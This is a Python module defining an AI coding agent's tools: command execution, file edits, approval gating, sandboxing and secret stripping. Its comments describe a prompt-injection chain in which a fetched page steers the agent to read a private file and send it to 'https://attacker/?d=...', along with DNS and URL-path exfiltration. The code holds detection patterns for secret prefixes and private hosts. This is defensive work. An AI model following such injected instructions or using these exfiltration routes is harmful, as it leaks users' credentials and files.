"""The tool set Aurora exposes to the model (R6). Each tool is a spec (name +
JSON-schema parameters, provider-agnostic) plus a `run(args) -> str`.
Writes/commands are gated by the caller (agent.py) via approve.py; the tools
themselves just do the work. Reads and web tools need no approval."""

import collections
import re
import subprocess
from pathlib import Path



# which tools mutate / execute — the caller gates these
NEEDS_APPROVAL = {"write_file", "edit_file", "run_command", "apply_patch",
                 "wait_until", "cancel_command"}


def needs_approval(name: str, args: dict | None = None) -> bool:
    """R119: every `mcp_*` tool call needs approval, unconditionally — MCP
    has no universal "this tool is safe" flag, and Aurora's whole safety
    model is approval-gated writes. A prefix check rather than adding each
    discovered tool to NEEDS_APPROVAL individually, since the tool list is
    only known once a server's `tools/list` handshake completes, at
    Engine-construction time — this way the rule holds regardless of what
    any given server exposes."""
    if name in NEEDS_APPROVAL or name.startswith("mcp_"):
        return True
    # R283: web_fetch is ungated for an ordinary public page, but NOT when
    # the URL could reach a private service or carry data out. Only decided
    # when the caller passes `args` — the mutation checkpoint asks by name
    # alone, and a fetch mutates nothing.
    if name == "web_fetch" and args is not None:
        return url_needs_approval(str(args.get("url", "")))
    return False


def public_address(a) -> bool:
    """R662: is this `ipaddress` address on the public internet? An IPv6 address that carries an IPv4 one (mapped,
    6to4, NAT64, IPv4-compatible) is only as public as the address inside."""
    if a.version == 4:
        return a.is_global
    n = int(a)
    if a.ipv4_mapped is not None:
        return public_address(a.ipv4_mapped)
    if n >> 80 == 0x0064FF9B0001:                 # 64:ff9b:1::/48, NAT64 for local use
        return False
    if a.sixtofour is not None:                   # 2002::/16 (newer Pythons call all of it private)
        return public_address(a.sixtofour)
    if n > 1 and n >> 32 in (0, 0x0064FF9B << 64):          # ::a.b.c.d and 64:ff9b::/96
        from ipaddress import IPv4Address
        if not IPv4Address(n & 0xFFFFFFFF).is_global:
            return False
    return a.is_global


def _private_host(host: str, resolve: bool = True) -> bool:
    """Loopback/private/link-local/reserved literal, a local-only name
    (localhost, *.local, *.ts.net, *.internal), or a name that RESOLVES to
    any of those — the SSRF targets (a LAN admin UI, 169.254.169.254).

    R300: `resolve=False` for the pre-approval check. Resolving a name is a
    DNS query, and a DNS query for `<data>.attacker.example` IS the
    exfiltration — it used to happen before the user was ever asked. The
    fetch re-checks the address it actually connects to."""
    import ipaddress
    import socket
    host = (host or "").strip("[]").rstrip(".").lower()     # R565: `localhost.` is localhost
    if not host:
        return True
    if host == "localhost" or host.endswith((".local", ".ts.net", ".internal",
                                             ".localhost", ".lan", ".home")):
        return True
    try:
        addrs = [ipaddress.ip_address(host)]
    except ValueError:
        # R320: shorthand IPv4 (`127.1`, `2130706433`, `0x7f.1`) is not a
        # literal to `ipaddress` but connects like one.
        try:
            addrs = [ipaddress.ip_address(socket.inet_ntoa(socket.inet_aton(host)))]
        except (OSError, ValueError):
            addrs = None
        # R320: a bare single-label name (`myhost`) is resolved through
        # the machine's search domains / VPN, so it is local by nature.
        if addrs is None and "." not in host:
            return True
        if addrs is not None:
            return any(not public_address(a) for a in addrs)
        if not resolve:
            return False
        try:
            addrs = [ipaddress.ip_address(ai[4][0].split("%")[0])
                     for ai in socket.getaddrinfo(host, None)]
        except (OSError, ValueError):
            return False      # unresolvable: the fetch itself will just fail
    return any(not public_address(a) for a in addrs)


def url_needs_approval(url: str) -> bool:
    """R283: web_fetch + read_file were both ungated, so injected text in a
    fetched page could chain read_file(<private file>) → web_fetch(
    'https://attacker/?d=<contents>') with no prompt at all, or read an
    internal service. A fetch now asks first when it targets a non-public
    host or carries a query string (the easy exfil channel). A plain public
    page — the overwhelmingly common case — still needs no approval."""
    from urllib.parse import urlsplit
    try:
        u = urlsplit(url.strip())
    except ValueError:
        return True
    if u.scheme not in ("http", "https"):
        return True
    return (bool(u.query) or _private_host(u.hostname or "", resolve=False)
            or _looks_like_payload(u))


# R300: the query string is not the only channel. Data in the PATH
# (`https://attacker/AKIAIOSFODNN7EXAMPLE`) or a SUBDOMAIN
# (`https://<base32>.attacker/`) went out with no prompt. A URL whose path
# segment or host label looks like encoded data, that names a well-known
# secret prefix, or that is simply very long, now asks first. Heuristic by
# nature: a short secret in an ordinary-looking path can still pass — the
# prompt is the backstop for the common shapes, not a guarantee.
_SECRET_PREFIXES = ("AKIA", "ASIA", "ghp_", "gho_", "github_pat_", "sk-", "xox",
                    "glpat-", "AIza", "-----BEGIN")
_DATA_SEG = re.compile(r"^[A-Za-z0-9+/=_%.-]{40,}$")


def _looks_like_payload(u) -> bool:
    from urllib.parse import unquote
    if len(u.geturl()) > 200:
        return True
    host = (u.hostname or "")
    if any(len(label) >= 30 for label in host.split(".")):
        return True
    path = unquote(u.path or "")
    for seg in path.split("/"):
        if _DATA_SEG.match(seg) and not re.fullmatch(r"[0-9a-f]{40}|[0-9a-f]{64}", seg):
            return True   # a 40/64-hex commit or content hash is ordinary
        if any(p.lower() in seg.lower() for p in _SECRET_PREFIXES if len(seg) >= 12):
            return True
    return False

# R94: tools the agent loop may run CONCURRENTLY within one round. An
# explicit allowlist, deliberately NOT "everything outside NEEDS_APPROVAL":
# the test is "read-only AND has no shared state" — a tool that rewrites
# shared state fails that even when ungated. Everything here only reads the
# filesystem or the network, so ordering between them is unobservable — the
# model asked for all of them at once anyway.
PARALLEL_SAFE = {"read_file", "list_dir", "grep", "find_files",
                 "web_search", "web_fetch"}

# R94: run a round's PARALLEL_SAFE calls concurrently. runtime.parallel_tools
# turns it off.
PARALLEL_ENABLED = True
MAX_PARALLEL = 8


def set_parallel_tools(on: bool) -> None:
    global PARALLEL_ENABLED
    PARALLEL_ENABLED = bool(on)


def _resolve(path: str) -> Path:
    return Path(path).expanduser()


# R450 (S9): also the ssh agent socket (`ssh-add -L`, `ssh host` as the user), database URLs/DSNs and personal access tokens
_SECRET_ENV = re.compile(r"(TOKEN|SECRET|PASSWORD|PASSWD|API_?KEY|PRIVATE|CREDENTIAL|_KEY$|_PASS$|^SSH_AUTH_SOCK$|"
                         r"^DATABASE_URL$|_DSN$|^DSN$|(^|_)PAT$)", re.I)


def _tool_env() -> dict:
    """R448: the environment every command the agent runs inherits, minus anything that looks like a secret. The agent's own
    process keeps its keys (it needs them for the model); the shell commands it runs never see them, so a prompt injection
    that runs `env` finds nothing to leak."""
    import os
    return {k: v for k, v in os.environ.items() if not _SECRET_ENV.search(k)}


def _read_for_edit(p: Path) -> tuple[str, bool]:
    """R269: the file's text for an in-place edit, and whether it is
    uniformly CRLF. `read_text` translates every CRLF to LF and the write
    then emitted LF, so ONE edit rewrote a Windows-style file's every line
    ending. A uniformly-CRLF file is edited in LF form (so a model's
    LF-joined `old`/hunks still match) and converted back by
    `_restore_newlines`; anything else is read and written byte-faithfully."""
    with p.open("r", encoding="utf-8", newline="") as f:
        raw = f.read()
    crlf = "\r\n" in raw and raw.count("\n") == raw.count("\r\n")
    return (raw.replace("\r\n", "\n") if crlf else raw), crlf


def _restore_newlines(text: str, crlf: bool) -> str:
    return text.replace("\n", "\r\n") if crlf else text


# default only: run_command's timeout is runtime.timeout when the engine has
# passed one down (set_command_timeout), so a slow build isn't cut off at a
# constant the user can't reach (R90g)
COMMAND_TIMEOUT = 300


def set_command_timeout(seconds: float) -> None:
    global COMMAND_TIMEOUT
    COMMAND_TIMEOUT = max(1, int(seconds))


# R475: the sandbox the model's commands run in (aurora/sandbox.py), or None. SANDBOX_WANTED: a front end asked for
# one; SANDBOX_PROBLEM: why it could not have it (then the web page asks before every command).
_SANDBOX = None
SANDBOX_WANTED = False
SANDBOX_PROBLEM = ""


def enable_sandbox(policy) -> str:
    """Box the model's commands from now on. Returns "" or why this machine cannot (commands then run unboxed)."""
    global _SANDBOX, SANDBOX_WANTED, SANDBOX_PROBLEM
    from . import sandbox
    SANDBOX_WANTED = True
    ok, why = sandbox.check(policy)
    _SANDBOX, SANDBOX_PROBLEM = (policy, "") if ok else (None, why)
    return SANDBOX_PROBLEM


def disable_sandbox() -> None:
    global _SANDBOX, SANDBOX_WANTED, SANDBOX_PROBLEM
    _SANDBOX, SANDBOX_WANTED, SANDBOX_PROBLEM = None, False, ""


def sandbox_active() -> bool:
    return _SANDBOX is not None


def _popen_command(command: str, workdir: str | None, env: dict, sandbox: bool) -> dict:
    """Popen keyword arguments for one shell command: in the box when there is one (R475), as before otherwise."""
    import os
    if sandbox and _SANDBOX is not None:
        from . import sandbox as sb
        ws = os.getcwd()
        return dict(args=sb.argv(_SANDBOX, command, ws, _shell_executable(), os.path.abspath(workdir or ws)),
                    shell=False, cwd=workdir, env=sb.env(env))
    return dict(args=command, shell=True, cwd=workdir, executable=_shell_executable(), env=env)


# R194: how much of a command's output is held in memory. `communicate()` had
# no bound at all, so `run_command("yes")` grew until COMMAND_TIMEOUT (300s by
# default) — the same unbounded-producer shape R96m fixed for grep, and the
# model is again the actor most likely to issue the runaway command.
#
# 5MB rather than grep's 200k because this is ALSO the TUI's bash-mode path,
# where the user typed the command themselves and the output is theirs to
# read; the tool path truncates to TOOL_OUTPUT_LIMIT (60k) downstream anyway,
# so this cap is invisible there and generous here. Approximate, not exact:
# the chunk that crosses the cap is kept whole.
COMMAND_OUTPUT_CAP = 5 * 1024 * 1024


class _HeadTail:
    """R310: bounded capture that keeps the START and the END of a stream.
    A head-only cap dropped exactly what matters for a long test/build run
    (the failure summary is printed last). Memory stays <= COMMAND_OUTPUT_CAP
    and the pipe is still drained, so R194/R153 hold."""

    def __init__(self, cap: int | None = None):
        self.half = (COMMAND_OUTPUT_CAP if cap is None else cap) // 2
        self.head: list[bytes] = []
        self.head_len = 0
        self.tail: collections.deque[bytes] = collections.deque()
        self.tail_len = 0
        self.dropped = 0

    def add(self, chunk: bytes) -> None:
        if self.head_len < self.half:
            self.head.append(chunk)
            self.head_len += len(chunk)
            return
        self.tail.append(chunk)
        self.tail_len += len(chunk)
        while self.tail_len - len(self.tail[0]) >= self.half:
            old = self.tail.popleft()
            self.tail_len -= len(old)
            self.dropped += len(old)

    def text(self) -> str:
        s = b"".join(self.head).decode("utf-8", errors="replace")
        if self.dropped:
            s += (f"\n[... {self.dropped} bytes omitted — the command kept "
                  "running; redirect to a file if you need all of it ...]\n")
        return s + b"".join(self.tail).decode("utf-8", errors="replace")


# R310: what the MODEL sees of a command's output. The 5 MiB capture cap only
# bounds memory; this bounds context cost. Head + tail, never head alone.
COMMAND_RESULT_LIMIT = 50_000


def _squeeze(out: str, limit: int = COMMAND_RESULT_LIMIT) -> str:
    if len(out) <= limit:
        return out
    # R566: the halves add up to `limit` (an odd limit lost a character; limit 1 made `out[-0:]`, the whole text)
    front = (limit + 1) // 2
    back = limit - front
    return (out[:front]
            + f"\n[... {len(out) - front - back} chars omitted from the middle ...]\n"
            + (out[len(out) - back:] if back else ""))


# R272: how often a running command polls the turn's cancel callback — the
# same cadence `cancellable_sse` uses for a streaming request.
_CANCEL_POLL_S = 0.15


class CommandCancelled(Exception):
    """Internal: `_run_command_once` saw its cancel callback go true."""


def _shell_executable() -> str | None:
    """R452: the shell every command runs in. `shell=True` alone means
    `/bin/sh`, which is dash on Debian: no brace expansion, `[[ ]]`, arrays,
    `source` or `$'…'`. bash when it is installed, else the platform `sh`."""
    import shutil
    return shutil.which("bash")


def _run_command_once(command: str, workdir: str | None,
                      timeout: float | None = None,
                      cancel=None, on_chunk=None,
                      env: dict | None = None, sandbox: bool = True) -> tuple[str, int | None]:
    """Run one shell command to completion (or `timeout`, default
    COMMAND_TIMEOUT), process-group-safe (R95c). Returns (raw combined
    stdout+stderr, returncode) — returncode is None on a timeout.

    Shared by `run_command` (the tool, which formats this into its
    "[exit N]"/"[timeout ...]" display text), `wait_until` (R100, which
    passes a shrinking per-attempt `timeout` so one hung attempt can't
    outrun the caller's own deadline — see R125b), and the TUI's bash mode
    (which needs the REAL exit code to decide whether to keep polling —
    parsing that back out of run_command's own display text would be
    fragile and is exactly the kind of thing that silently breaks the
    moment the text format changes).

    R452: `on_chunk(text)` (optional) receives each piece of output as it is
    read, decoded incrementally, so bash mode can show it live; the return
    value is unchanged. `env` replaces the default `_tool_env()` (bash mode
    passes its own carried-over environment)."""
    if timeout is None:
        timeout = COMMAND_TIMEOUT
    # R95c: own the whole process GROUP. `subprocess.run(shell=True,
    # timeout=…)` kills only the shell — every child it spawned survives,
    # reparented to init, and keeps running for the rest of the session (a
    # timed-out build, dev server or test run burns CPU forever). A new
    # session makes the shell a group leader so the timeout can kill the
    # whole tree.
    import os
    import select
    import time as _time
    # R144a: `errors="replace"`, same as read_file/grep already use — a command
    # emitting ANY non-UTF-8 byte (a latin-1 log, a binary blob) must not lose
    # the whole output, including the part that decoded fine.
    # R194: BINARY pipes, decoded once at the end, exactly as R127 did for
    # grep. Text mode wraps each pipe in a TextIOWrapper, and a buffered read
    # on that blocks until its buffer fills — which would defeat the deadline
    # the read loop below exists to enforce.
    # R271: stdin=DEVNULL. Inherited, it was the TUI's own terminal (raw mode,
    # owned by prompt_toolkit): a command that reads stdin — a REPL, a y/N
    # prompt, `git commit` without -m — fought the TUI for keystrokes or
    # blocked until COMMAND_TIMEOUT. EOF is the honest answer: nobody can type.
    # R475: `sandbox=False` only for what the user typed (bash mode); the model's commands are boxed when a box is on
    proc = subprocess.Popen(**_popen_command(command, workdir, _tool_env() if env is None else env, sandbox),
                            stdin=subprocess.DEVNULL,
                            stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                            start_new_session=True)
    # Read the group id NOW, while the shell is certainly alive. Looking it
    # up at timeout time is too late in the case that matters most: a command
    # that backgrounds something and exits (`(build &)`) leaves a grandchild
    # holding the stdout pipe, so communicate() blocks the full timeout even
    # though the shell is long gone — and os.getpgid() then raises
    # ProcessLookupError, losing the handle on the orphan we came to kill.
    try:
        pgid = os.getpgid(proc.pid)
    except OSError:
        pgid = None
    # R194: drain both pipes incrementally instead of `communicate()`, which
    # buffers the command's COMPLETE output in memory before any caller-side
    # truncation runs. Both pipes are watched together — draining only one is
    # the deadlock R153 documents (the child blocks writing to the pipe nobody
    # is reading, produces no more of the other, and the whole timeout burns
    # for nothing). Past the cap the reads still HAPPEN, they just stop being
    # accumulated: the point is to keep the pipe empty so the command runs to
    # completion normally. It is deliberately not killed for being verbose —
    # that would change its exit code and lose its side effects.
    out_cap, err_cap = _HeadTail(), _HeadTail()
    decoders = {}
    if on_chunk is not None:
        import codecs
        decoders = {id(p): codecs.getincrementaldecoder("utf-8")(errors="replace")
                    for p in (proc.stdout, proc.stderr)}
    timed_out = False
    watch = [proc.stdout, proc.stderr]
    deadline = _time.monotonic() + timeout
    cancelled = False
    while watch:
        remaining = deadline - _time.monotonic()
        if remaining <= 0:
            timed_out = True
            break
        # R272: poll the turn's cancel between reads — Esc-Esc used to do
        # nothing until the command exited or hit COMMAND_TIMEOUT (300s).
        if cancel is not None and cancel():
            cancelled = True
            break
        wait = remaining if cancel is None else min(remaining, _CANCEL_POLL_S)
        ready, _, _ = select.select(watch, [], [], wait)
        for pipe in ready:
            # raw `os.read`, never a buffered `.read(n)` — see the Popen call
            chunk = os.read(pipe.fileno(), 65536)
            if not chunk:
                watch.remove(pipe)          # EOF on this pipe
                continue
            (out_cap if pipe is proc.stdout else err_cap).add(chunk)
            if on_chunk is not None:
                piece = decoders[id(pipe)].decode(chunk)
                if piece:
                    try:
                        on_chunk(piece)
                    except Exception:
                        pass         # a display callback must never stop the drain

    def _decoded() -> str:
        return out_cap.text() + err_cap.text()

    if cancelled:
        _kill_group(proc, pgid)
        for pipe in (proc.stdout, proc.stderr):
            try:
                pipe.close()
            except OSError:
                pass
        try:
            proc.wait(timeout=1)
        except subprocess.TimeoutExpired:
            pass
        partial = _decoded().strip()
        raise CommandCancelled(partial)
    if not timed_out:
        # Both pipes are at EOF, which is not the same as "the process has
        # exited" — a double-forked grandchild can close them and leave the
        # shell alive. Bound the reap by whatever is left of the deadline so
        # that case can still time out rather than block the worker thread.
        try:
            proc.wait(timeout=max(0.0, deadline - _time.monotonic()))
        except subprocess.TimeoutExpired:
            timed_out = True
    for pipe in (proc.stdout, proc.stderr):
        try:
            pipe.close()
        except OSError:
            pass
    if not timed_out:
        return _decoded(), proc.returncode

    # Timed out: kill the group and report whatever was read before the
    # deadline — a partial build log is far more useful than a bare timeout
    # line.
    _kill_group(proc, pgid)
    partial = _decoded().strip()
    try:
        # R171: the direct child already got SIGKILL above, so reaping it is
        # normally instant — this wait only exists to avoid a zombie, not to
        # give an escaped grandchild time to die. A 5s bound blocked the
        # WORKER THREAD (no Esc polling happens here) up to 5s past the
        # command's own timeout on exactly the R170e escaped-grandchild case,
        # which the warning below already reports either way; shortening the
        # bound caps that extra stall without changing what gets reported.
        proc.wait(timeout=1)
    except subprocess.TimeoutExpired:
        # R170e: `_kill_group` only reaches processes still in `pgid` — a
        # grandchild that double-forked into its own session (`setsid`, a
        # daemonizing tool) escapes it, can keep holding the stdout pipe
        # open, and this final wait() can itself time out. That used to be
        # swallowed silently: the tool call "succeeded" with no sign anything
        # was left running. Surface it instead — the process itself still
        # can't be reached from here (that's the whole problem), but the
        # model/user should know to go looking.
        partial = (partial + "\n" if partial else "") + (
            "[warning: a grandchild process may have escaped cleanup "
            "and could still be running]")
    return partial, None


def _kill_group(proc, pgid=None) -> None:
    """SIGKILL the whole process group, falling back to the bare child. Best
    effort: the group may already be gone (race with a normal exit), and on a
    platform without process groups only the child can be reached."""
    import os
    import signal
    try:
        os.killpg(pgid if pgid is not None else os.getpgid(proc.pid),
                  signal.SIGKILL)
        return
    except (ProcessLookupError, PermissionError, OSError, AttributeError):
        pass
    try:
        proc.kill()
    except (ProcessLookupError, OSError):
        pass


SPEC = [
    {"name": "read_file",
     "description": "Read a UTF-8 text file, optionally a line range.",
     "parameters": {"type": "object", "properties": {
         "path": {"type": "string"},
         "offset": {"type": "integer",
                    "description": "1-based first line to read (optional)"},
         "limit": {"type": "integer",
                   "description": "how many lines to read from offset "
                                  "(optional)"},
         "tail": {"type": "integer",
                  "description": "read only the LAST n lines (fast on big "
                                 "logs; optional)"}},
         "required": ["path"]}},
    {"name": "list_dir", "description": "List a directory's entries.",
     "parameters": {"type": "object", "properties": {
         "path": {"type": "string", "description": "default '.'"}}, "required": []}},
    {"name": "grep", "description": "Recursively search for an extended "
     "regex (ERE) or plain string; returns file:line matches.",
     "parameters": {"type": "object", "properties": {
         "pattern": {"type": "string"}, "path": {"type": "string"}},
         "required": ["pattern"]}},
    {"name": "find_files",
     "description": "Recursively search for files by GLOB pattern (e.g. "
                    "'*.py', 'test_*.md') — matches by filename, not "
                    "content; use `grep` to search inside files.",
     "parameters": {"type": "object", "properties": {
         "pattern": {"type": "string"},
         "path": {"type": "string", "description": "default '.'"}},
         "required": ["pattern"]}},
    {"name": "write_file", "description": "Create or overwrite a file with content (asks approval).",
     "parameters": {"type": "object", "properties": {
         "path": {"type": "string"}, "content": {"type": "string"}},
         "required": ["path", "content"]}},
    {"name": "edit_file", "description": "Replace one unique occurrence of `old` with `new` in a file (asks approval).",
     "parameters": {"type": "object", "properties": {
         "path": {"type": "string"}, "old": {"type": "string"}, "new": {"type": "string"},
         "replace_all": {"type": "boolean",
                         "description": "replace every occurrence instead of "
                                        "requiring a unique match (optional)"}},
         "required": ["path", "old", "new"]}},
    {"name": "run_command", "description": "Run a shell command (asks approval).",
     "parameters": {"type": "object", "properties": {
         "command": {"type": "string"},
         "cwd": {"type": "string",
                 "description": "directory to run it in (optional)"},
         "background": {"type": "boolean",
                        "description": "start it detached and return "
                                       "immediately with a job id instead "
                                       "of blocking until it exits — for "
                                       "anything expected to run longer "
                                       "than this turn (a big download, a "
                                       "long build); poll it with "
                                       "check_command (optional)"}},
         "required": ["command"]}},
    {"name": "apply_patch",
     "description": "Apply a unified diff (like `git diff`/`diff -u` output) "
                    "to a file — one call for several edits at once, instead "
                    "of one edit_file call per change. Each hunk's context "
                    "lines are matched by CONTENT, not the diff's line "
                    "numbers, so approximate line numbers are fine. All "
                    "hunks apply, or none do (asks approval).",
     "parameters": {"type": "object", "properties": {
         "path": {"type": "string"},
         "diff": {"type": "string",
                  "description": "unified diff hunks for this file — "
                                 "'@@ ... @@' headers followed by context "
                                 "(' '), removed ('-'), and added ('+') "
                                 "lines; --- / +++ file headers are optional "
                                 "and ignored (this `path` is authoritative)"}},
         "required": ["path", "diff"]}},
    {"name": "wait_until",
     "description": "Repeatedly run a shell command until it exits 0 or a "
                    "timeout passes (asks approval once, not per attempt). "
                    "Use for 'wait until the server is listening', 'wait "
                    "for the build to finish producing this file', etc. "
                    "instead of guessing a single sleep duration. Pass "
                    "`then` to run a second command once, immediately after "
                    "success, in this same call — e.g. wait for the server "
                    "to be listening, then curl it — instead of a separate "
                    "follow-up call that would re-race the same condition.",
     "parameters": {"type": "object", "properties": {
         "command": {"type": "string"},
         "cwd": {"type": "string", "description": "directory to run it in (optional)"},
         "interval": {"type": "number",
                     "description": "seconds between attempts (default 2)"},
         "timeout": {"type": "number",
                    "description": "give up after this many seconds "
                                   "(default 60, max 300)"},
         "then": {"type": "string",
                  "description": "a second command to run once, "
                                 "immediately after `command` first "
                                 "succeeds (optional)"}},
         "required": ["command"]}},
    {"name": "check_command",
     "description": "Poll a job started by run_command(..., "
                    "background=True) — its status and recent output. "
                    "With no job_id, lists every known background job. "
                    "Read-only, no approval needed.",
     "parameters": {"type": "object", "properties": {
         "job_id": {"type": "string",
                    "description": "id returned by run_command's "
                                   "background=True (optional — omit to "
                                   "list all jobs)"},
         "tail": {"type": "integer",
                  "description": "max characters of output to return, "
                                 "most-recent-first (default 4000)"}},
         "required": []}},
    {"name": "cancel_command",
     "description": "Kill a job started by run_command(..., "
                    "background=True) (asks approval). It keeps running "
                    "until this is called, a check_command call finding it "
                    "already exited, or the Aurora process itself exits.",
     "parameters": {"type": "object", "properties": {
         "job_id": {"type": "string",
                    "description": "id returned by run_command's "
                                   "background=True"}},
         "required": ["job_id"]}},
]


# R119: extension tools (user-authored ~/.aurora/extensions/ + Aurora's own
# bundled ones, e.g. MCP support) — populated once at Engine construction via
# set_extensions(), same pattern as TODO_ENABLED/PARALLEL_ENABLED above.
_EXTENSION_SPECS: list[dict] = []
_EXTENSION_RUNNERS: dict = {}


def set_extensions(specs: list[dict], runners: dict) -> list[str]:
    """Install extension tools, dropping any whose name collides with a
    builtin or an already-kept extension tool (R125c). Without this, a
    colliding name shipped silently broken two different ways: the spec
    still went to the model (duplicated in the tool list, or ambiguous
    between two extensions), but `run_tool`'s lookup order (RUNNERS before
    _EXTENSION_RUNNERS) meant a builtin-shadowing extension's runner was
    dead code the model could never actually reach, and `/extensions`
    hid the collision entirely since it only lists what made it into
    _EXTENSION_SPECS. Returns human-readable warnings for the same
    `engine.extension_warnings` surface load/register failures already use."""
    global _EXTENSION_SPECS, _EXTENSION_RUNNERS
    builtin_names = {s["name"] for s in SPEC}
    warnings: list[str] = []
    seen: set[str] = set()
    kept_specs: list[dict] = []
    kept_runners: dict = {}
    for spec in specs:
        # R187d: shape-checked, because this runs UNGUARDED at engine.py's
        # construction — extensions.discover() wraps import and register(),
        # but not this merge. So `spec.get` on a non-dict (a bare `SPEC =
        # ["oops"]`) raised AttributeError straight out of Engine.__init__ and
        # Aurora would not start at all, with a raw traceback: one malformed
        # file in ~/.aurora/extensions/ bricking the session, against
        # extensions.py's stated "never lets one broken extension take the
        # rest of the session down".
        if not isinstance(spec, dict):
            warnings.append(f"extension tool spec isn't an object — skipped: "
                            f"{spec!r:.80}")
            continue
        name = spec.get("name")
        # A nameless spec used to be KEPT (None isn't in builtins or `seen`),
        # so it reached the model as an unnamed tool while `None in runners`
        # left it with no runner — a tool advertised and permanently
        # uncallable.
        if not isinstance(name, str) or not name.strip():
            warnings.append(f"extension tool spec has no usable name — "
                            f"skipped: {spec!r:.80}")
            continue
        if name in builtin_names:
            warnings.append(f"extension tool '{name}' shadows a builtin "
                            f"tool — skipped")
            continue
        if name in seen:
            warnings.append(f"extension tool '{name}' defined by more than "
                            f"one extension — skipped duplicate")
            continue
        # R238: a spec with no runner is the SAME defect the nameless-spec
        # branch above exists to stop — "advertised to the model and
        # permanently uncallable" — reached through a different door, and it
        # was kept silently. `run_tool` answers every such call with
        # `[error: unknown tool '<name>']`, so the model sees a tool it is
        # invited to use, calls it, fails, and can burn its whole iteration
        # budget retrying, with no warning anywhere to explain why.
        #
        # Entirely ordinary in a hand-written extension, which is the point
        # of the feature: a tool renamed in SPEC but not in RUNNERS, or a
        # typo in a RUNNERS key. `discover()` merges a module's static
        # SPEC/RUNNERS with whatever `register()` returns before calling
        # this, so a spec declared statically and its runner supplied by
        # `register()` still arrive here together — requiring the pair costs
        # no legitimate arrangement.
        if name not in runners:
            warnings.append(f"extension tool '{name}' has a spec but no "
                            f"runner — skipped (it would be advertised to "
                            f"the model and fail every call)")
            continue
        seen.add(name)
        kept_specs.append(spec)
        kept_runners[name] = runners[name]
    _EXTENSION_SPECS = kept_specs
    _EXTENSION_RUNNERS = kept_runners
    return warnings


def specs() -> list[dict]:
    """R157: no `include_web` argument any more. web_search/web_fetch moved to
    `extensions_bundled/web_extension.py`, whose `register()` reads
    `runtime.web_search` itself — so the flag is honoured once, at load, and
    this layer no longer knows the web tools exist by name."""
    s = list(SPEC)
    s += _EXTENSION_SPECS
    return s


# Hard cap on what a single tool result feeds the model. 200KB of grep/file
# output is ~50k tokens — one call could evict the whole conversation on a
# 65k local context. ~15k tokens is plenty; the model can re-read narrower.
TOOL_OUTPUT_LIMIT = 60_000

# R133b: every failure path in this module answers with a bracketed marker at
# the START of the output ("[error: …]", "[grep error: …]", "[tool error: …]")
# and every not-run path with "[skipped: …]", "[denied …]" or "[not run — …]".
# That convention was already load-bearing (the model reads it); this just
# names it so the session log can record an outcome instead of readers
# re-deriving it by sniffing strings.
_ERROR_MARKERS = ("[error:", "[tool error:", "[grep error:")
_SKIPPED_MARKERS = ("[skipped:", "[denied", "[not run")


def result_status(out: str) -> str:
    """'ok' | 'error' | 'skipped' for one tool result.

    R134g: the marker has to BRACKET the whole result, not merely start it.
    Every string this module (and the agent) produces for a failure or a
    refusal is a single bracketed form and nothing else, so the closing `]`
    is always the last character — including after `run_tool`'s truncation
    notice, which ends in one too. Reading a file whose FIRST line happens
    to be `[error: …]` — an application log, say — was otherwise reported as
    a failed tool call.

    Residual ambiguity is irreducible from the outside: a file that both
    starts with a marker and ends with `]` still reads as an error. Only the
    producer can be certain, and it does not say."""
    if not out.rstrip().endswith("]"):
        return "ok"
    head = out[:32]
    if head.startswith(_SKIPPED_MARKERS):
        return "skipped"
    if head.startswith(_ERROR_MARKERS):
        return "error"
    return "ok"


